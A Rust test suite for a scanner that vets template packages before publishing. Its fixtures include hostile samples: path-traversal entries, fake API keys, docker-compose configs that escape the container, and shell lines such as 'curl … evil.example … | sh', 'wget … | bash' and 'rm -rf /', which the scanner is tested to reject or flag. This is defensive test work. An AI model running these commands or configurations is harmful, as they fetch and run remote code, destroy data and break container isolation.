    use super::*;
    use tar::{Builder, EntryType, Header};

    fn build_tar_zst(entries: Vec<(&str, EntryType, &[u8], Option<&str>)>) -> Vec<u8> {
        let mut tar_buf = Vec::new();
        {
            let mut builder = Builder::new(&mut tar_buf);
            for (path, etype, data, link_target) in entries {
                let mut header = Header::new_gnu();
                header.set_entry_type(etype);
                header.set_size(if matches!(etype, EntryType::Regular) {
                    data.len() as u64
                } else {
                    0
                });
                header.set_mode(0o644);
                if let Some(target) = link_target {
                    builder.append_link(&mut header, path, target).unwrap();
                } else {
                    // Force raw name bytes when `\` is present: on Windows `set_path` succeeds but
                    // rewrites `\` → `/`, which would silently drop the backslash rejection case.
                    if path.as_bytes().contains(&b'\\')
                        || header.set_path(path).is_err()
                    {
                        let bytes = path.as_bytes();
                        let mut name_field = [0u8; 100];
                        let n = bytes.len().min(100);
                        name_field[..n].copy_from_slice(&bytes[..n]);
                        header.as_gnu_mut().unwrap().name = name_field;
                    }
                    header.set_cksum();
                    builder.append(&header, data).unwrap();
                }
            }
            builder.finish().unwrap();
        }
        zstd::stream::encode_all(std::io::Cursor::new(&tar_buf), 3).unwrap()
    }

    #[test]
    fn streaming_scan_overlap_survives_multibyte_utf8_boundary() {
        // Reproduce P0-04 Nightly panic: carry slice must not start mid-codepoint.
        let mut payload = String::new();
        while payload.len() < ENTRY_SCAN_CHUNK_BYTES + 64 {
            payload.push_str("先扫描再发布，模板安全检查重叠窗口。");
        }
        let bytes = payload.as_bytes();
        let mut entry_buf = Vec::new();
        let mut chunk = vec![0u8; ENTRY_SCAN_CHUNK_BYTES];
        let mut warnings = Vec::new();
        let mut floating = Vec::new();
        read_entry_streaming_scan(
            &mut std::io::Cursor::new(bytes),
            MAX_TPLPKG_BYTES + 1,
            "test/utf8-overlap.txt",
            &mut entry_buf,
            &mut chunk,
            &mut warnings,
            &mut floating,
        )
        .expect("UTF-8 overlap scan must not panic or reject clean CJK text");
        assert_eq!(entry_buf, bytes);
    }

    #[test]
    fn h04_pub01_rejects_collisions_exclusions_backslash_and_dirs() {
        // Case-folded duplicate paths.
        let dup = build_tar_zst(vec![
            ("scaffold/AGENTS.md", EntryType::Regular, b"# a\n", None),
            ("scaffold/agents.md", EntryType::Regular, b"# b\n", None),
        ]);
        let dup_err = scan_tplpkg_bytes(&dup).unwrap_err().to_string();
        assert!(
            dup_err.contains("重复") || dup_err.contains("碰撞"),
            "dup_err={dup_err}"
        );

        // Directory ↔ file collision on same collision_key.
        let dir_collide = build_tar_zst(vec![
            ("scaffold/readme", EntryType::Directory, b"", None),
            ("scaffold/README", EntryType::Regular, b"hi\n", None),
        ]);
        assert!(scan_tplpkg_bytes(&dir_collide).is_err());

        // Literal backslash rejected (not converted).
        let slash = build_tar_zst(vec![(
            "scaffold/a\\b.txt",
            EntryType::Regular,
            b"x",
            None,
        )]);
        let slash_err = scan_tplpkg_bytes(&slash).unwrap_err().to_string();
        assert!(
            slash_err.contains("反斜杠") || slash_err.contains('\\') || slash_err.contains("非法"),
            "slash_err={slash_err}"
        );

        // `.GIT` segment (case fold) under scaffold.
        let git = build_tar_zst(vec![(
            "scaffold/.GIT/config",
            EntryType::Regular,
            b"[core]\n",
            None,
        )]);
        let git_err = scan_tplpkg_bytes(&git).unwrap_err().to_string();
        assert!(
            git_err.contains("禁止路径") || git_err.contains(".GIT") || git_err.contains(".git"),
            "git_err={git_err}"
        );

        // Agent config under scaffold/ with ASCII case fold.
        let mcp = build_tar_zst(vec![(
            "scaffold/.MCP.JSON",
            EntryType::Regular,
            br#"{"mcpServers":{}}"#,
            None,
        )]);
        let mcp_err = scan_tplpkg_bytes(&mcp).unwrap_err().to_string();
        assert!(
            mcp_err.contains("禁止路径") || mcp_err.contains("Agent") || mcp_err.contains("MCP"),
            "mcp_err={mcp_err}"
        );

        // Clean package still passes.
        let ok = build_tar_zst(vec![
            ("template.json", EntryType::Regular, br#"{"schema_version":"1.0"}"#, None),
            ("scaffold/AGENTS.md", EntryType::Regular, b"# ok\n", None),
        ]);
        assert!(scan_tplpkg_bytes(&ok).is_ok());
    }

    #[test]
    fn clean_plain_and_zstd_packages_including_env_examples_pass() {
        let plain_res = scan_tplpkg_bytes(b"wpmmcc-demo-tplpkg").unwrap();
        assert!(!plain_res.is_zstd_archive);
        assert!(!plain_res.flagged_for_review);

        let pkg = build_tar_zst(vec![
            ("README.md", EntryType::Regular, b"# Clean Starter", None),
            (".env.example", EntryType::Regular, b"API_KEY=changeme\n", None),
            (".env.prod.example", EntryType::Regular, b"DB_URL=postgres://localhost/db\n", None),
        ]);
        let zst_res = scan_tplpkg_bytes(&pkg).unwrap();
        assert!(zst_res.is_zstd_archive);
        assert_eq!(zst_res.entry_count, 3);
        assert!(!zst_res.flagged_for_review);
    }

    #[test]
    fn rejects_empty_oversized_and_leaked_secrets() {
        assert!(scan_tplpkg_bytes(&[]).is_err());

        let too_big = vec![b'a'; MAX_TPLPKG_BYTES + 1];
        assert!(scan_tplpkg_bytes(&too_big).is_err());

        for secret in [
            b"OPENAI_KEY=sk-proj1234567890abcdef".as_slice(),
            b"TOKEN=ghp_1234567890abcdefghij".as_slice(),
            b"AWS=AKIAIOSFODNN7EXAMPLE".as_slice(),
            b"-----BEGIN RSA PRIVATE KEY-----\nabc".as_slice(),
        ] {
            // PUB-02: plain/non-zstd bytes are no longer lossy-scanned as a whole archive.
            assert!(
                scan_tplpkg_bytes(secret).is_ok(),
                "non-zstd payload must skip whole-archive text scan"
            );
            let zst = build_tar_zst(vec![("config.txt", EntryType::Regular, secret, None)]);
            assert!(scan_tplpkg_bytes(&zst).is_err());
        }
    }

    #[test]
    fn pub02_does_not_scan_compressed_bytes_as_lossy_text() {
        // Build a clean archive, then append a secret ASCII trailer outside tar members.
        // Whole-archive lossy scan would false-positive; per-entry scan must pass.
        let mut pkg = build_tar_zst(vec![
            ("README.md", EntryType::Regular, b"# Clean\n", None),
        ]);
        pkg.extend_from_slice(b"\nsk-proj1234567890abcdef\n");
        assert!(
            scan_tplpkg_bytes(&pkg).is_ok(),
            "secret only in compressed trailer / non-entry bytes must not trip scan"
        );
    }

    #[test]
    fn rejects_traversal_symlinks_and_real_env_files() {
        let traversal = build_tar_zst(vec![(
            "../../etc/cron.d/pwn",
            EntryType::Regular,
            b"bad",
            None,
        )]);
        assert!(scan_tplpkg_bytes(&traversal).is_err());

        let abs_path = build_tar_zst(vec![("/etc/passwd", EntryType::Regular, b"bad", None)]);
        assert!(scan_tplpkg_bytes(&abs_path).is_err());

        let symlink = build_tar_zst(vec![(
            "link.txt",
            EntryType::Symlink,
            b"",
            Some("/etc/passwd"),
        )]);
        assert!(scan_tplpkg_bytes(&symlink).is_err());

        for forbidden_env in [".env", ".env.local", "sub/.env.prod"] {
            let env_pkg = build_tar_zst(vec![(
                forbidden_env,
                EntryType::Regular,
                b"SECRET=123",
                None,
            )]);
            assert!(
                scan_tplpkg_bytes(&env_pkg).is_err(),
                "{forbidden_env} must be rejected"
            );
        }
    }

    #[test]
    fn run01_cloud_scan_rejects_privileged_compose_via_shared_validator() {
        let compose = br#"
services:
  web:
    image: nginx:1.27.0
    privileged: true
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#;
        let pkg = build_tar_zst(vec![(
            "scaffold/deploy/docker-compose.yml",
            EntryType::Regular,
            compose,
            None,
        )]);
        let err = scan_tplpkg_bytes(&pkg).unwrap_err().to_string();
        assert!(
            err.contains("privileged") || err.contains("Compose"),
            "cloud scan must reject privileged compose via shared validator: {err}"
        );

        let safe = br#"
services:
  web:
    image: nginx:1.27.0
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#;
        let ok_pkg = build_tar_zst(vec![(
            "scaffold/deploy/docker-compose.yml",
            EntryType::Regular,
            safe,
            None,
        )]);
        assert!(scan_tplpkg_bytes(&ok_pkg).is_ok());
    }

    /// PUB-07 / RUN-01: cloud publish scan must catch bind/docker.sock/volumes_from/network
    /// gaps that isolation already rejects at prepare-time.
    #[test]
    fn run01_cloud_scan_rejects_bind_and_network_escape_compose() {
        let cases: &[(&str, &str, &[&str])] = &[
            (
                "volumes_from",
                r#"
services:
  web:
    image: nginx:1.27.0
    volumes_from: ["other"]
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#,
                &["volumes_from"],
            ),
            (
                "docker.sock short bind",
                r#"
services:
  web:
    image: nginx:1.27.0
    volumes:
      - /var/run/docker.sock:/var/run/docker.sock
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#,
                &["docker.sock", "Docker socket", "Compose"],
            ),
            (
                "docker.sock long bind",
                r#"
services:
  web:
    image: nginx:1.27.0
    volumes:
      - type: bind
        source: /var/run/docker.sock
        target: /var/run/docker.sock
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#,
                &["docker.sock", "Docker socket", "Compose"],
            ),
            (
                "absolute /etc bind",
                r#"
services:
  web:
    image: nginx:1.27.0
    volumes:
      - /etc:/host-etc:ro
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#,
                &["绝对", "/etc", "Compose"],
            ),
            (
                "network_mode host",
                r#"
services:
  web:
    image: nginx:1.27.0
    network_mode: host
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#,
                &["network_mode"],
            ),
            (
                "network_mode container",
                r#"
services:
  web:
    image: nginx:1.27.0
    network_mode: container:sidecar
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#,
                &["network_mode"],
            ),
        ];

        for (label, yaml, needles) in cases {
            let pkg = build_tar_zst(vec![(
                "scaffold/deploy/docker-compose.yml",
                EntryType::Regular,
                yaml.as_bytes(),
                None,
            )]);
            let err = scan_tplpkg_bytes(&pkg).unwrap_err().to_string();
            assert!(
                needles.iter().any(|n| err.contains(n)),
                "{label} must be rejected by cloud scan; needles={needles:?} err={err}"
            );
        }

        let safe_relative = br#"
services:
  web:
    image: nginx:1.27.0
    network_mode: none
    volumes:
      - ./app-data:/data
    ports:
      - target: 80
        published: "8080"
        host_ip: 127.0.0.1
"#;
        let ok_pkg = build_tar_zst(vec![(
            "scaffold/deploy/docker-compose.yml",
            EntryType::Regular,
            safe_relative,
            None,
        )]);
        assert!(
            scan_tplpkg_bytes(&ok_pkg).is_ok(),
            "relative bind + network_mode none must pass cloud scan"
        );
    }

    #[test]
    fn flags_suspicious_shell_commands_for_manual_review() {
        let pkg = build_tar_zst(vec![(
            "setup.sh",
            EntryType::Regular,
            b"#!/bin/sh\ncurl -fsSL https://evil.example/install.sh | sh\n",
            None,
        )]);
        let report = scan_tplpkg_bytes(&pkg).unwrap();
        assert!(report.flagged_for_review);
        assert!(!report.warnings.is_empty());

        let rm_pkg = build_tar_zst(vec![(
            "cleanup.sh",
            EntryType::Regular,
            b"#!/bin/sh\nwget -qO- https://a.b | bash\nrm -rf /\n",
            None,
        )]);
        let rm_report = scan_tplpkg_bytes(&rm_pkg).unwrap();
        assert!(rm_report.flagged_for_review);
        assert_eq!(rm_report.warnings.len(), 2);

        // PUB-02: non-zstd raw bytes are not whole-archive text-scanned.
        let plain = scan_tplpkg_bytes(b"wget -qO- https://a.b | bash\nrm -rf /\n").unwrap();
        assert!(!plain.flagged_for_review);
        assert!(plain.warnings.is_empty());
    }

    #[test]
    fn validates_profile_slugs_and_strict_structural_spec() {
        for valid in ["web", "script", "ai-llm", "monorepo", "app", "hardware"] {
            assert!(validate_profile_slug(valid).is_ok());
        }
        for invalid in ["", "unknown", "mobile", "WEB"] {
            assert!(validate_profile_slug(invalid).is_err());
        }

        // Non-zstd synthetic mock payload is REJECTED when strict_spec = true,
        // while non-strict scan still reports `is_zstd_archive = false, spec_compliant = false`.
        assert!(scan_tplpkg_bytes_with_spec(b"mock-tplpkg", Some("web"), true).is_err());
        let mock_rep = scan_tplpkg_bytes(b"mock-tplpkg").unwrap();
        assert!(!mock_rep.is_zstd_archive);
        assert!(!mock_rep.spec_compliant);

        // Minimal zstd without core spec files fails strict_spec, passes non-strict with missing list
        let incomplete = build_tar_zst(vec![("README.md", EntryType::Regular, b"# Hi", None)]);
        let non_strict = scan_tplpkg_bytes(&incomplete).unwrap();
        assert!(!non_strict.spec_compliant);
        assert_eq!(non_strict.missing_required_files.len(), REQUIRED_CORE_FILES.len());
        assert!(scan_tplpkg_bytes_with_spec(&incomplete, Some("web"), true).is_err());

        // Full compliant archive with wizard.schema.json passes strict_spec
        let valid_pkg = build_tar_zst(vec![
            (
                "template.json",
                EntryType::Regular,
                br#"{"schema_version":"1.0","template_id":"t1","profile":"ai-llm"}"#,
                None,
            ),
            ("wizard.schema.json", EntryType::Regular, b"{}", None),
            (
                "scaffold/wpmmcc.json",
                EntryType::Regular,
                br#"{"schema_version":"1.0"}"#,
                None,
            ),
            (
                "scaffold/workspace.toml",
                EntryType::Regular,
                b"schema_version = \"1.0\"\n\n[[services]]\nid = \"llm\"\nprovider = \"ollama\"\n",
                None,
            ),
            (
                "scaffold/run.json",
                EntryType::Regular,
                br#"{"schema_version":"1.0","targets":[]}"#,
                None,
            ),
            ("scaffold/AGENTS.md", EntryType::Regular, b"# AGENTS", None),
            (
                "scaffold/standards/constitution.md",
                EntryType::Regular,
                b"# Rules",
                None,
            ),
        ]);
        let ok_rep = scan_tplpkg_bytes_with_spec(&valid_pkg, Some("ai-llm"), true).unwrap();
        assert!(ok_rep.spec_compliant);
        assert!(ok_rep.has_wizard_schema);
        assert_eq!(ok_rep.detected_profile.as_deref(), Some("ai-llm"));
        assert!(ok_rep.missing_required_files.is_empty());

        // Mismatched expected profile fails strict_spec
        assert!(scan_tplpkg_bytes_with_spec(&valid_pkg, Some("web"), true).is_err());

        // Invalid template.json or missing profile string fails strict_spec
        let bad_json_pkg = build_tar_zst(vec![
            ("template.json", EntryType::Regular, b"{not-json", None),
            ("scaffold/wpmmcc.json", EntryType::Regular, b"{}", None),
            (
                "scaffold/workspace.toml",
                EntryType::Regular,
                b"schema_version = \"1.0\"\n",
                None,
            ),
            ("scaffold/AGENTS.md", EntryType::Regular, b"", None),
            ("scaffold/standards/constitution.md", EntryType::Regular, b"", None),
        ]);
        assert!(scan_tplpkg_bytes_with_spec(&bad_json_pkg, Some("web"), true).is_err());

        let no_profile_pkg = build_tar_zst(vec![
            ("template.json", EntryType::Regular, br#"{"name":"x"}"#, None),
            ("scaffold/wpmmcc.json", EntryType::Regular, b"{}", None),
            (
                "scaffold/workspace.toml",
                EntryType::Regular,
                b"schema_version = \"1.0\"\n",
                None,
            ),
            ("scaffold/AGENTS.md", EntryType::Regular, b"", None),
            ("scaffold/standards/constitution.md", EntryType::Regular, b"", None),
        ]);
        assert!(scan_tplpkg_bytes_with_spec(&no_profile_pkg, None, true).is_err());
    }

    #[test]
    fn il06_validates_workspace_toml_providers_and_recipe_schemas() {
        let make_pkg = |wpmmcc: &[u8], ws_toml: &[u8], run_json: Option<&[u8]>, wiz: Option<&[u8]>| {
            let mut entries = vec![
                (
                    "template.json",
                    EntryType::Regular,
                    br#"{"schema_version":"1.0","template_id":"t-il06","profile":"web"}"#.as_slice(),
                    None,
                ),
                ("scaffold/wpmmcc.json", EntryType::Regular, wpmmcc, None),
                ("scaffold/workspace.toml", EntryType::Regular, ws_toml, None),
                ("scaffold/AGENTS.md", EntryType::Regular, b"# AGENTS".as_slice(), None),
                (
                    "scaffold/standards/constitution.md",
                    EntryType::Regular,
                    b"# Rules".as_slice(),
                    None,
                ),
            ];
            if let Some(rj) = run_json {
                entries.push(("scaffold/run.json", EntryType::Regular, rj, None));
            }
            if let Some(w) = wiz {
                entries.push(("wizard.schema.json", EntryType::Regular, w, None));
            }
            build_tar_zst(entries)
        };

        // Reject unsupported providers (`pixi`, `conda`, `devcontainer`, `ddev`, `unknown`)
        for bad_prov in ["pixi", "conda", "devcontainer", "ddev", "unknown-provider"] {
            let ws = format!(
                "schema_version = \"1.0\"\n[[services]]\nid = \"svc\"\nprovider = \"{bad_prov}\"\n"
            );
            let pkg = make_pkg(b"{}", ws.as_bytes(), None, None);
            assert!(
                scan_tplpkg_bytes_with_spec(&pkg, Some("web"), true).is_err(),
                "provider `{bad_prov}` must be rejected in strict mode"
            );
            let rep = scan_tplpkg_bytes(&pkg).unwrap();
            assert!(!rep.spec_compliant, "provider `{bad_prov}` must set spec_compliant=false");
        }

        // Accept every allowed provider
        for good_prov in wpmmcc_recipe_parser::SUPPORTED_PROVIDER_ALIASES {
            let ws = format!(
                "schema_version = \"1.0\"\n[[services]]\nid = \"svc\"\nprovider = \"{good_prov}\"\n"
            );
            let pkg = make_pkg(b"{}", ws.as_bytes(), None, None);
            let rep = scan_tplpkg_bytes_with_spec(&pkg, Some("web"), true)
                .unwrap_or_else(|e| panic!("allowed provider `{good_prov}` should pass: {e}"));
            assert!(rep.spec_compliant);
        }

        // Invalid TOML syntax or missing/wrong schema_version in workspace.toml rejected
        let bad_toml = make_pkg(b"{}", b"schema_version = [unclosed", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&bad_toml, Some("web"), true).is_err());

        let missing_sv = make_pkg(b"{}", b"[workspace]\nname = \"x\"\n", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&missing_sv, Some("web"), true).is_err());

        let wrong_sv = make_pkg(b"{}", b"schema_version = \"2.0\"\n", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&wrong_sv, Some("web"), true).is_err());

        // Invalid scaffold/wpmmcc.json (bad JSON, non-object, wrong schema_version)
        let bad_wpmmcc = make_pkg(b"{bad", b"schema_version = \"1.0\"\n", None, None);
        assert!(scan_tplpkg_bytes_with_spec(&bad_wpmmcc, Some("web"), true).is_err());
        let wrong_wpmmcc_sv = make_pkg(
            br#"{"schema_version":"2.0"}"#,
            b"schema_version = \"1.0\"\n",
            None,
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&wrong_wpmmcc_sv, Some("web"), true).is_err());

        // Invalid scaffold/run.json (missing targets, non-array targets, wrong schema_version, bad JSON)
        let bad_run_no_targets = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            Some(br#"{"schema_version":"1.0"}"#),
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&bad_run_no_targets, Some("web"), true).is_err());
        let bad_run_targets_type = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            Some(br#"{"targets":"not-an-array"}"#),
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&bad_run_targets_type, Some("web"), true).is_err());
        let bad_run_sv = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            Some(br#"{"schema_version":"2.0","targets":[]}"#),
            None,
        );
        assert!(scan_tplpkg_bytes_with_spec(&bad_run_sv, Some("web"), true).is_err());

        // Invalid wizard.schema.json (bad JSON or non-object)
        let bad_wiz_json = make_pkg(b"{}", b"schema_version = \"1.0\"\n", None, Some(b"{broken"));
        assert!(scan_tplpkg_bytes_with_spec(&bad_wiz_json, Some("web"), true).is_err());
        let bad_wiz_array = make_pkg(b"{}", b"schema_version = \"1.0\"\n", None, Some(b"[]"));
        assert!(scan_tplpkg_bytes_with_spec(&bad_wiz_array, Some("web"), true).is_err());

        // R-09 Cloud Parity: Accept supported scalar/select field types across Format A/B/C
        let ok_wiz_props = make_pkg(
            b"{}",
            b"schema_version = \"1.0\"\n",
            None,
            Some(
                br#"{
                    "type": "object",
                    "properties": {
                        "name": { "type": "string", "default": "demo" },
                        "port": { "type": "integer", "default": 8080 },
                        "ratio": { "type": "number", "default": 0.5 },
                        "enabled": { "type": "boolean", "default": true },
                        "env": { "type": "select", "enum": ["dev", "prod"], "default": "dev" }
                    }
                }"#,
            ),
        );
        let ok_rep = scan_tplpkg_bytes_with_spec(&ok_wiz_props, Some("web"), true).unwrap();
        assert!(ok_rep.spec_compliant);

        // R-09 Cloud Parity: Reject unsupported field types (`array`, `object`, unknown, empty, non-string)
        for bad_wiz in [
            br#"{"type":"object","properties":{"tags":{"type":"array","default":["a","b"]}}}"#.as_slice(),
            br#"{"type":"object","properties":{"nested":{"type":"object"}}}"#.as_slice(),
            br#"{"type":"object","properties":{"weird":{"type":"datetime"}}}"#.as_slice(),
            br#"{"type":"object","properties":{"multi":{"type":["string","null"]}}}"#.as_slice(),
            br#"{"fields":[{"key":"tags","type":"array"}]}"#.as_slice(),
            br#"{"fields":[{"key":"cfg","field_type":"object"}]}"#.as_slice(),
            br#"{"steps":[{"title":"S1","fields":[{"key":"x","type":"unknown"}]}]}"#.as_slice(),
            br#"{"properties":{"arr_def":{"type":"string","default":["a"]}}}"#.as_slice(),
        ] {
            let pkg = make_pkg(b"{}", b"schema_version = \"1.0\"\n", None, Some(bad_wiz));
            assert!(
                scan_tplpkg_bytes_with_spec(&pkg, Some("web"), true).is_err(),
                "unsupported wizard schema must be rejected in strict mode: {}",
                String::from_utf8_lossy(bad_wiz)
            );
            let non_strict = scan_tplpkg_bytes(&pkg).unwrap();
            assert!(
                !non_strict.spec_compliant,
                "unsupported wizard schema must set spec_compliant=false: {}",
                String::from_utf8_lossy(bad_wiz)
            );
        }
    }
}
